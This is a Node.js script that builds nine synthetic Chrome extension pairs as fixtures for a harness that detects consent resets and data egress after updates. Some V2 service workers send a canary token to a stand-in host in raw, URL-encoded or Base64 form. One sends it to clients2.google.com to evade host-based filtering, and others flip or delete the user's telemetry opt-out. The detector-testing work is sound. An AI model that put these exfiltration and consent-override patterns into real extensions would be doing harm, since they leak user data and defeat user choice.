'use strict';
/**
 * P015-T003 fixture builder (F09 added by T013, 2026-11-07).
 *
 * Builds 9 pairs of synthetic MV3 extensions (04_fixtures/F01..F09), each
 * pair sharing one extension identity (one key.pem -> one extension ID)
 * with versions 1.0.0 (V1) -> 2.0.0 (V2). Every pair is packed with the
 * same Chrome packer S0 used, so V1/V2 are genuine installable CRX files.
 *
 * Per-fixture behaviour is injected into the service worker as a BEHAVIOR
 * constant (update handler + canary action); the content script is the
 * same observer in all fixtures. V1 is always the plain observer (update
 * handler 'none', canary action 'ignore'); only V2 carries the behaviour
 * under test.
 *
 * Idempotency / freeze rules:
 *  - If a fixture's fixture.json already exists and the source files are
 *    byte-identical to the recorded SHAs, the CRX is NOT repacked (a
 *    repack would change the CRX SHA because the packer stamps file
 *    mtimes into the ZIP). Missing CRX + unchanged sources is an error:
 *    a frozen CRX must never be silently rebuilt with a different SHA.
 *  - --force-rebuild deliberately re-freezes: it repacks and rewrites
 *    fixture.json SHAs. It must only be used when a fixture's behaviour
 *    spec changes on purpose, and the re-freeze must be logged in the
 *    T003 handoff (it also invalidates the frozen expected.json, which
 *    must then be regenerated).
 *
 * Usage:
 *   node 04_fixtures/build-fixtures.cjs [--force-rebuild]
 *
 * Outputs per fixture (04_fixtures/F0x/):
 *   key.pem, v1/{manifest.json,sw.js,content.js}, v2/{...},
 *   v1.crx, v2.crx, fixture.json, README.md, SHA256SUMS.txt
 * Outputs at 04_fixtures/:
 *   FIXTURE_MATRIX.md (table only; the top-level FIXTURE_SHA256SUMS.txt
 *   is written by generate-expected.cjs, after expected.json exists)
 *
 * Sources of truth:
 *  - Behaviour + expected result per fixture: IMPLEMENTATION_PLAN.md
 *    §8.2 / PROJECT_BOOK.md §11 / RESULT_CLASSIFICATION.md §10.
 *  - CRX packing method: 07_evidence/s0/build-fixture.cjs (S0).
 *  - The two known harness defects in 07_evidence/s0/MUSE_VERIFY.md are
 *    NOT fixed here; nothing in this builder depends on them.
 */

const fs = require('fs');
const path = require('path');
const crypto = require('crypto');
const { execFileSync, execSync } = require('child_process');

const ROOT = path.resolve(__dirname, '..');
const FIXTURES_DIR = path.join(ROOT, '04_fixtures');
// Chrome binary: same resolution as S0 (Playwright cache, chrome-linux64).
// NOTE: the hardcoded /opt/playwright-browsers/... path from the T003 brief
// does NOT exist on this VM; use the ms-playwright cache instead.
function resolveChrome() {
  const home = process.env.HOME || '/home/hatch';
  for (const rev of ['chromium-1254', 'chromium-1248']) {
    const p = path.join(home, '.cache/ms-playwright', rev, 'chrome-linux64/chrome');
    if (fs.existsSync(p)) return p;
  }
  throw new Error('no Playwright Chromium found under ~/.cache/ms-playwright (tried chromium-1254, chromium-1248)');
}
const CHROME = resolveChrome();
const UPDATE_URL = 'http://127.0.0.1:8901/update.xml';
const MOCK_HOST = '127.0.0.1:8901';

const FORCE_REBUILD = process.argv.includes('--force-rebuild');

// ---------------------------------------------------------------------------
// Fixture specifications (frozen by the implementation plan / RESULT_CLASSIFICATION).
// ---------------------------------------------------------------------------
const FIXTURES = {
  F01: {
    title: 'Retain opt-out, local fetch only',
    behaviour: 'V2 onInstalled update handler leaves consent untouched (telemetryEnabled stays false); the V2 service worker receives the canary from the mock AI page and answers with a GET of the local mock page only — no canary in any request.',
    expectedResult: 'PASS_SCENARIO',
    rule: 'R5',
    updateAvailable: true,
    consentAfter: 'OPTED_OUT',
    updateHandler: 'none',
    canaryAction: 'local-fetch',
  },
  F02: {
    title: 'Opt-out reset to opted-in on update',
    behaviour: 'V2 onInstalled update handler unconditionally writes telemetryEnabled=true; the V2 service worker ignores the canary (no egress at all).',
    expectedResult: 'OPT_OUT_RESET',
    rule: 'R3',
    updateAvailable: true,
    consentAfter: 'OPTED_IN',
    updateHandler: 'reset-true',
    canaryAction: 'ignore',
  },
  F03: {
    title: 'Raw canary egress',
    behaviour: 'V2 onInstalled update handler leaves consent untouched; the V2 service worker sends the raw (unencoded) canary in a GET to http://telemetry.example.test/collect?data=<canary>.',
    expectedResult: 'CANARY_EGRESS',
    rule: 'R2',
    updateAvailable: true,
    consentAfter: 'OPTED_OUT',
    updateHandler: 'none',
    canaryAction: 'egress-raw',
  },
  F04: {
    title: 'URL-encoded canary egress',
    behaviour: 'V2 onInstalled update handler leaves consent untouched; the V2 service worker sends the URL-encoded canary in a GET to http://telemetry.example.test/collect?data=<encodeURIComponent(canary)>.',
    expectedResult: 'CANARY_EGRESS',
    rule: 'R2',
    updateAvailable: true,
    consentAfter: 'OPTED_OUT',
    updateHandler: 'none',
    canaryAction: 'egress-url',
  },
  F05: {
    title: 'Base64 canary egress',
    behaviour: 'V2 onInstalled update handler leaves consent untouched; the V2 service worker sends the Base64 canary in a GET to http://telemetry.example.test/collect?data=<btoa(canary)>.',
    expectedResult: 'CANARY_EGRESS',
    rule: 'R2',
    updateAvailable: true,
    consentAfter: 'OPTED_OUT',
    updateHandler: 'none',
    canaryAction: 'egress-base64',
  },
  F06: {
    title: 'Other outbound request while opted out',
    behaviour: 'V2 onInstalled update handler leaves consent untouched; the V2 service worker sends an external GET to http://telemetry.example.test/ping that contains no canary in any encoding (a canary-free beacon while opted out).',
    expectedResult: 'OUTBOUND_WHILE_OPTED_OUT',
    rule: 'R4',
    updateAvailable: true,
    consentAfter: 'OPTED_OUT',
    updateHandler: 'none',
    canaryAction: 'egress-ping',
  },
  F07: {
    title: 'Consent key removed on update (UNKNOWN)',
    behaviour: 'V2 onInstalled update handler removes the telemetryEnabled key entirely; the V2 service worker ignores the canary (no egress at all). The consent probe can no longer read a value.',
    expectedResult: 'INCOMPLETE',
    rule: 'R1',
    updateAvailable: true,
    consentAfter: 'UNKNOWN',
    updateHandler: 'remove-key',
    canaryAction: 'ignore',
  },
  F08: {
    title: 'No real update event (feed serves V1 only)',
    behaviour: 'The update feed serves V1 only (update.available=false), so the update check returns no_update and no onInstalled reason=update event is ever observed; the V1 service worker ignores the canary (no egress at all).',
    expectedResult: 'INCOMPLETE',
    rule: 'R1',
    updateAvailable: false,
    consentAfter: 'OPTED_OUT',
    updateHandler: 'none',
    canaryAction: 'ignore',
  },
  F09: {
    title: 'Raw canary egress to a Chrome-internal host (host-rule escape)',
    behaviour: 'V2 onInstalled update handler leaves consent untouched; the V2 service worker sends the raw (unencoded) canary in a GET to http://clients2.google.com/collect?data=<canary> — a Chrome-internal host (T012 F-09: the old host-rule-only converter would have excluded this request as Chrome background traffic and missed the egress; with CDP attribution the request is positively identified as extension-initiated and kept). Added by T013 (P015-T013); F01–F08 are unchanged.',
    expectedResult: 'CANARY_EGRESS',
    rule: 'R2',
    updateAvailable: true,
    consentAfter: 'OPTED_OUT',
    updateHandler: 'none',
    canaryAction: 'egress-raw',
    canaryHost: 'clients2.google.com',
  },
};

function sha256(file) {
  return crypto.createHash('sha256').update(fs.readFileSync(file)).digest('hex');
}

function write(file, content) {
  fs.mkdirSync(path.dirname(file), { recursive: true });
  fs.writeFileSync(file, content);
}

function makeManifest({ id, name, version, description, publicKeyB64 }) {
  return {
    manifest_version: 3,
    name,
    version,
    description,
    update_url: UPDATE_URL,
    key: publicKeyB64,
    permissions: ['storage'],
    host_permissions: ['<all_urls>'],
    background: { service_worker: 'sw.js' },
    content_scripts: [
      {
        matches: [`http://${MOCK_HOST}/mock-ai.html*`],
        js: ['content.js'],
        run_at: 'document_idle',
      },
    ],
    externally_connectable: { matches: [`http://${MOCK_HOST}/*`] },
  };
}

function swSource({ fixtureId, version, behavior }) {
  // canaryHost is a BUILD-TIME parameter (default telemetry.example.test):
  // the host literal is interpolated here, so F01–F08 — which do not set
  // canaryHost — generate byte-identical sw.js to before (freeze guard).
  // Only F09 sets canaryHost ('clients2.google.com').
  const canaryHost = behavior.canaryHost || 'telemetry.example.test';
  return `'use strict';
// ConsentReplay fixture ${fixtureId} ${version} service worker.
// Behaviour (frozen by T003, see 04_fixtures/${fixtureId}/README.md):
//   updateHandler=${behavior.updateHandler}, canaryAction=${behavior.canaryAction}
const SINK = 'http://${MOCK_HOST}/event';
const CONSENT_KEY = 'telemetryEnabled';
const BEHAVIOR = ${JSON.stringify(behavior)};

async function postEvent(payload) {
  try {
    await fetch(SINK, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload),
    });
  } catch (_) {
    // The sink is best-effort; storage.local is the authoritative record.
  }
}

chrome.runtime.onInstalled.addListener(async (details) => {
  if (details.reason === 'update') {
    if (BEHAVIOR.updateHandler === 'reset-true') {
      await chrome.storage.local.set({ [CONSENT_KEY]: true });
    } else if (BEHAVIOR.updateHandler === 'remove-key') {
      await chrome.storage.local.remove(CONSENT_KEY);
    }
  }
  const store = await chrome.storage.local.get([CONSENT_KEY, 'consentreplay_last_event']);
  const event = {
    kind: 'onInstalled',
    reason: details.reason,
    previousVersion: details.previousVersion || null,
    version: chrome.runtime.getManifest().version,
    consentValue: CONSENT_KEY in store ? store[CONSENT_KEY] : null,
    at: new Date().toISOString(),
  };
  await chrome.storage.local.set({ consentReplayLastEvent: event });
  await postEvent(event);
});

chrome.runtime.onMessage.addListener((msg, sender, sendResponse) => {
  (async () => {
    try {
      if (msg && msg.type === 'readConsent') {
        const store = await chrome.storage.local.get([CONSENT_KEY]);
        sendResponse({ consentValue: CONSENT_KEY in store ? store[CONSENT_KEY] : null });
      } else if (msg && msg.type === 'writeConsent') {
        await chrome.storage.local.set({ [CONSENT_KEY]: msg.value });
        sendResponse({ ok: true });
      } else if (msg && msg.type === 'requestUpdateCheck') {
        chrome.runtime.requestUpdateCheck((status, details2) => {
          sendResponse({ status, details: details2 || null });
        });
      } else if (msg && msg.type === 'canary') {
        const result = await handleCanary(msg.value);
        sendResponse(result);
      } else {
        sendResponse({ ok: false, error: 'unknown message type' });
      }
    } catch (e) {
      sendResponse({ ok: false, error: String(e && e.message || e) });
    }
  })();
  return true;
});

async function handleCanary(canary) {
  const at = new Date().toISOString();
  if (BEHAVIOR.canaryAction === 'ignore') {
    return { ok: true, action: 'ignored' };
  }
  if (BEHAVIOR.canaryAction === 'local-fetch') {
    // F01: the worker touches only the local mock page; the canary is
    // never placed in any request.
    const r = await fetch('http://${MOCK_HOST}/mock-ai.html', { method: 'GET' });
    await postEvent({ kind: 'activity', action: 'local-fetch', status: r.status, at });
    return { ok: true, action: 'local-fetch', status: r.status };
  }
  const targets = [];
  if (BEHAVIOR.canaryAction === 'egress-raw') {
    targets.push({ encoding: 'raw', url: 'http://${canaryHost}/collect?data=' + canary });
  } else if (BEHAVIOR.canaryAction === 'egress-url') {
    targets.push({ encoding: 'url', url: 'http://${canaryHost}/collect?data=' + encodeURIComponent(canary) });
  } else if (BEHAVIOR.canaryAction === 'egress-base64') {
    targets.push({ encoding: 'base64', url: 'http://${canaryHost}/collect?data=' + btoa(canary) });
  } else if (BEHAVIOR.canaryAction === 'egress-ping') {
    // F06: an external beacon with no canary in any encoding.
    targets.push({ encoding: 'none', url: 'http://${canaryHost}/ping' });
  } else {
    return { ok: false, error: 'unknown canaryAction ' + BEHAVIOR.canaryAction };
  }
  const results = [];
  for (const t of targets) {
    let status = null;
    let error = null;
    try {
      const r = await fetch(t.url, { method: 'GET' });
      status = r.status;
    } catch (e) {
      error = String(e && e.message || e);
    }
    results.push({ encoding: t.encoding, status, error, url: t.url });
  }
  await postEvent({ kind: 'egress', canary: BEHAVIOR.canaryAction === 'egress-ping' ? null : canary, results, at });
  return { ok: true, action: 'egress', results };
}
`;
}

function contentSource(fixtureId) {
  return `'use strict';
// ConsentReplay fixture ${fixtureId} content script (identical observer in
// every fixture): read the canary token from the mock AI page and hand it
// to the service worker. The worker decides what (if anything) to do.
(function () {
  const el = document.getElementById('canary');
  const value = el ? el.textContent.trim() : null;
  if (value) {
    chrome.runtime.sendMessage({ type: 'canary', value });
  }
})();
`;
}

function extensionIdFromPublicKeyDer(spkiDer) {
  // Chrome's real extension-ID algorithm (copied from S0 build-fixture.cjs,
  // verified against the S0 fixture: it derives ddajimppneepildllmanlkpighcfnhoj).
  const digest = crypto.createHash('sha256').update(spkiDer).digest().subarray(0, 16);
  const normal = '0123456789abcdef';
  const crx = 'abcdefghijklmnop';
  return digest.toString('hex').split('').map((c) => crx[normal.indexOf(c)]).join('');
}

function generateKey(dir) {
  // Node crypto only (NOT `openssl rsa -pubin`: on this VM's OpenSSL 3.0.13
  // that command fails with "Could not read public key" even for a valid
  // PKCS#8 key.pem, including S0's own key).
  const keyPath = path.join(dir, 'key.pem');
  let privateKey;
  if (fs.existsSync(keyPath)) {
    privateKey = crypto.createPrivateKey(fs.readFileSync(keyPath));
  } else {
    const { privateKey: pk } = crypto.generateKeyPairSync('rsa', { modulusLength: 2048 });
    privateKey = pk;
    fs.writeFileSync(keyPath, privateKey.export({ type: 'pkcs8', format: 'pem' }), { mode: 0o600 });
  }
  const publicKey = crypto.createPublicKey(privateKey);
  const spkiDer = publicKey.export({ type: 'spki', format: 'der' });
  const publicKeyB64 = spkiDer.toString('base64');
  const id = extensionIdFromPublicKeyDer(spkiDer);
  return { keyPath, publicKeyB64, id };
}

function packExtension(dir, keyPath) {
  // Chrome's own packer, same invocation as S0 (no --headless: headless=new breaks packing).
  execFileSync(CHROME, ['--no-sandbox', `--pack-extension=${dir}`, `--pack-extension-key=${keyPath}`], { stdio: 'pipe' });
}

function buildFixture(fixtureId, spec) {
  const dir = path.join(FIXTURES_DIR, fixtureId);
  fs.mkdirSync(dir, { recursive: true });

  const { keyPath, publicKeyB64, id } = generateKey(dir);
  const name = `ConsentReplay Fixture ${fixtureId}`;
  const manifestV1 = makeManifest({ id, name, version: '1.0.0', description: `T003 fixture ${fixtureId} V1 — plain observer (${spec.title}).`, publicKeyB64 });
  const manifestV2 = makeManifest({ id, name, version: '2.0.0', description: `T003 fixture ${fixtureId} V2 — ${spec.title}.`, publicKeyB64 });
  const swV1 = swSource({ fixtureId, version: 'V1', behavior: { updateHandler: 'none', canaryAction: 'ignore' } });
  // canaryHost is passed through when set (F09 only); for F01–F08 it is
  // undefined, JSON.stringify drops it, and the generated sw.js is
  // byte-identical to before.
  const swV2 = swSource({ fixtureId, version: 'V2', behavior: { updateHandler: spec.updateHandler, canaryAction: spec.canaryAction, canaryHost: spec.canaryHost } });
  const content = contentSource(fixtureId);

  const existing = path.join(dir, 'fixture.json');
  let frozen = null;
  if (fs.existsSync(existing)) frozen = JSON.parse(fs.readFileSync(existing, 'utf8'));

  const sources = {
    'v1/manifest.json': JSON.stringify(manifestV1, null, 2) + '\n',
    'v2/manifest.json': JSON.stringify(manifestV2, null, 2) + '\n',
    'v1/sw.js': swV1,
    'v2/sw.js': swV2,
    'v1/content.js': content,
    'v2/content.js': content,
  };

  // Freeze guard: if a frozen fixture.json exists, the sources must be
  // byte-identical to the recorded SHAs; otherwise refuse (unless forced).
  if (frozen && !FORCE_REBUILD) {
    for (const [rel, content2] of Object.entries(sources)) {
      const recorded = frozen.sourceFiles && frozen.sourceFiles[rel];
      const actual = crypto.createHash('sha256').update(content2).digest('hex');
      if (recorded && recorded !== actual) {
        throw new Error(`${fixtureId}: source ${rel} changed after freeze (recorded ${recorded.slice(0, 12)}..., now ${actual.slice(0, 12)}...). Refusing to repack; use --force-rebuild only for a deliberate re-freeze.`);
      }
    }
    if (frozen.extensionId !== id) throw new Error(`${fixtureId}: extension ID changed after freeze (${frozen.extensionId} -> ${id}). Refusing.`);
  }

  for (const [rel, content2] of Object.entries(sources)) write(path.join(dir, rel), content2);

  const crxV1 = path.join(dir, 'v1.crx');
  const crxV2 = path.join(dir, 'v2.crx');
  const needRepack = FORCE_REBUILD || !fs.existsSync(crxV1) || !fs.existsSync(crxV2);
  if (needRepack) {
    if (frozen && !FORCE_REBUILD) {
      throw new Error(`${fixtureId}: CRX missing but fixture.json is frozen. Refusing to silently rebuild (a repack changes the CRX SHA). Use --force-rebuild for a deliberate re-freeze and regenerate expected.json.`);
    }
    packExtension(path.join(dir, 'v1'), keyPath);
    packExtension(path.join(dir, 'v2'), keyPath);
    if (!fs.existsSync(crxV1) || !fs.existsSync(crxV2)) {
      throw new Error(`${fixtureId}: Chrome packer did not produce both CRX files.`);
    }
  }

  const fixture = {
    fixtureId,
    title: spec.title,
    extensionId: id,
    v1: { version: '1.0.0', manifest: 'v1/manifest.json', crx: 'v1.crx', crxSha256: sha256(crxV1), crxBytes: fs.statSync(crxV1).size },
    v2: { version: '2.0.0', manifest: 'v2/manifest.json', crx: 'v2.crx', crxSha256: sha256(crxV2), crxBytes: fs.statSync(crxV2).size },
    // Mirror of v1/v2 in the exact shape S0's server.cjs expects
    // (fixture.packages.v1/v2 with .crx + .version for updateXml).
    packages: {
      v1: { version: '1.0.0', crx: 'v1.crx', crxSha256: sha256(crxV1), crxBytes: fs.statSync(crxV1).size },
      v2: { version: '2.0.0', crx: 'v2.crx', crxSha256: sha256(crxV2), crxBytes: fs.statSync(crxV2).size },
    },
    behaviour: spec.behaviour,
    expectedResult: spec.expectedResult,
    expectedRule: spec.rule,
    update: { available: spec.updateAvailable },
    consent: { before: 'OPTED_OUT', after: spec.consentAfter },
    updateHandler: spec.updateHandler,
    canaryAction: spec.canaryAction,
    sourceFiles: Object.fromEntries(
      Object.entries(sources).map(([rel, c]) => [rel, crypto.createHash('sha256').update(c).digest('hex')]),
    ),
    packaging: { tool: 'Chrome packer (same invocation as S0 build-fixture.cjs)', sameKey: true, manifestVersion: 3 },
  };
  write(path.join(dir, 'fixture.json'), JSON.stringify(fixture, null, 2) + '\n');

  const readme = `# Fixture ${fixtureId} — ${spec.title}

- **Extension ID:** \`${id}\` (same for V1 and V2; one key.pem)
- **Versions:** V1 \`1.0.0\` → V2 \`2.0.0\`, manifest_version 3
- **Expected result:** \`${spec.expectedResult}\` (rule ${spec.rule}, see RESULT_CLASSIFICATION.md §4)
- **Update available:** ${spec.updateAvailable ? 'yes (feed serves V2 in update phase)' : 'no (feed serves V1 only; update.available=false)'}
- **Consent:** OPTED_OUT before → \`${spec.consentAfter}\` after
- **V1 CRX:** \`v1.crx\` — SHA-256 \`${fixture.v1.crxSha256}\` (${fixture.v1.crxBytes} bytes)
- **V2 CRX:** \`v2.crx\` — SHA-256 \`${fixture.v2.crxSha256}\` (${fixture.v2.crxBytes} bytes)

## Behaviour

${spec.behaviour}

V1 is always the plain observer (update handler \`none\`, canary action \`ignore\`).
V2: update handler \`${spec.updateHandler}\`, canary action \`${spec.canaryAction}\`.

## How to verify

- Static + live checks: \`npm run test:fixtures\` (from the project root).
- Hashes only: \`npm run verify:fixture-hashes\`.
- Single-fixture live check in real Chrome: \`node 04_fixtures/live-check-one.cjs ${fixtureId}\`.

## Freeze note

The expected report is frozen in \`expected.json\` (generated by
\`04_fixtures/generate-expected.cjs\`) before any evaluator exists (T009).
The CRX files are frozen artifacts: never repack them silently — a repack
changes the CRX SHA. See \`build-fixtures.cjs\` for the freeze guard.
`;
  write(path.join(dir, 'README.md'), readme);

  write(path.join(dir, 'SHA256SUMS.txt'),
    `${fixture.v1.crxSha256}  v1.crx\n${fixture.v2.crxSha256}  v2.crx\n`);

  console.log(`${fixtureId}: id=${id} v1=${fixture.v1.crxSha256.slice(0, 12)}... v2=${fixture.v2.crxSha256.slice(0, 12)}... expected=${spec.expectedResult}`);
  return fixture;
}

function writeMatrix(fixtures) {
  const rows = Object.entries(fixtures).map(([id, f]) => {
    const spec = FIXTURES[id];
    return `| ${id} | ${spec.title} | ${spec.expectedResult} | ${spec.rule} | ${spec.updateAvailable ? 'yes' : 'no'} | OPTED_OUT → ${spec.consentAfter} | \`${f.extensionId}\` |`;
  });
  const content = `# P015 Fixture Matrix (T003)

9 pairs of synthetic MV3 extensions, each pair sharing one extension identity
(one key.pem, versions 1.0.0 → 2.0.0). Expected results follow
IMPLEMENTATION_PLAN.md §8.2 / PROJECT_BOOK.md §11 /
RESULT_CLASSIFICATION.md §4 (priority R1 INCOMPLETE → R2 CANARY_EGRESS →
R3 OPT_OUT_RESET → R4 OUTBOUND_WHILE_OPTED_OUT → R5 PASS_SCENARIO →
R6 NO_EGRESS_OBSERVED).

| Fixture | Behaviour | Expected | Rule | Update available | Consent before → after | Extension ID |
|---|---|---|---|---|---|---|
${rows.join('\n')}

## Notes

- **Freeze:** the expected report for every fixture is frozen in
  \`F0x/expected.json\` (see \`generate-expected.cjs\`) before any evaluator
  exists (T009). The CRX files are frozen artifacts; never repack them
  silently — a repack changes the CRX SHA (see \`build-fixtures.cjs\`).
- **F01 vs F06:** F01's V2 service worker fetches only the local mock page
  (E8: at least one V2-phase event, no sink event) → PASS_SCENARIO. F06's
  V2 service worker sends a canary-free external beacon (E7: sink event,
  E6 false) → OUTBOUND_WHILE_OPTED_OUT.
- **F07 vs F08:** both are INCOMPLETE by R1, for different missing evidence:
  F07 has a real update event but consentAfter is UNKNOWN (key removed);
  F08 has no real update event at all (feed serves V1 only).
- **F09 (T013):** F03's raw-canary egress, but to a Chrome-internal host
  (\`clients2.google.com\`). The old host-rule-only converter would have
  excluded it as Chrome background traffic and missed the egress; with
  CDP attribution the request is positively identified as
  extension-initiated and kept → CANARY_EGRESS (R2). F09's expected
  report was frozen by T013 (P015-T013), not T003 — see
  \`F09/expected.json\` (\`frozenBy: P015-T013\`).
- **T005 runner contract (from MUSE_VERIFY.md):** the runner must clean the
  profile directory before every run (a stale V2 install blocks the V1
  install event), must honour \`fixture.json\` \`update.available=false\`
  by keeping the feed in install phase, and must record a V2-phase
  network event even when the request stays local (E8) — otherwise F01
  would fall through to NO_EGRESS_OBSERVED instead of PASS_SCENARIO.
- **Observer note (THREAT_MODEL T-05):** the fixtures are not instrumented
  by an observer — the V1/V2 packages are the originals, so in every
  frozen expected report \`v1InstrumentedSha256 == v1OriginalSha256\` and
  \`v2InstrumentedSha256 == v2OriginalSha256\`, and
  \`updateEvent.observerInstrumented == true\` (the event is observed
  through the fixture's own service-worker event log, not a modified
  package).
- **Live verification:** \`npm run test:fixtures\` replays every fixture in
  real Chrome (fresh temp profile per fixture, unshare -rn network
  namespace) and asserts the observed update event, consent transition
  and egress evidence match the frozen expected report. Results are in
  \`07_evidence/t003/live/\`.
`;
  write(path.join(FIXTURES_DIR, 'FIXTURE_MATRIX.md'), content);
}

function main() {
  const built = {};
  for (const [id, spec] of Object.entries(FIXTURES)) {
    built[id] = buildFixture(id, spec);
  }
  writeMatrix(built);
  console.log(`built 9 fixtures -> ${FIXTURES_DIR}`);
}

main();
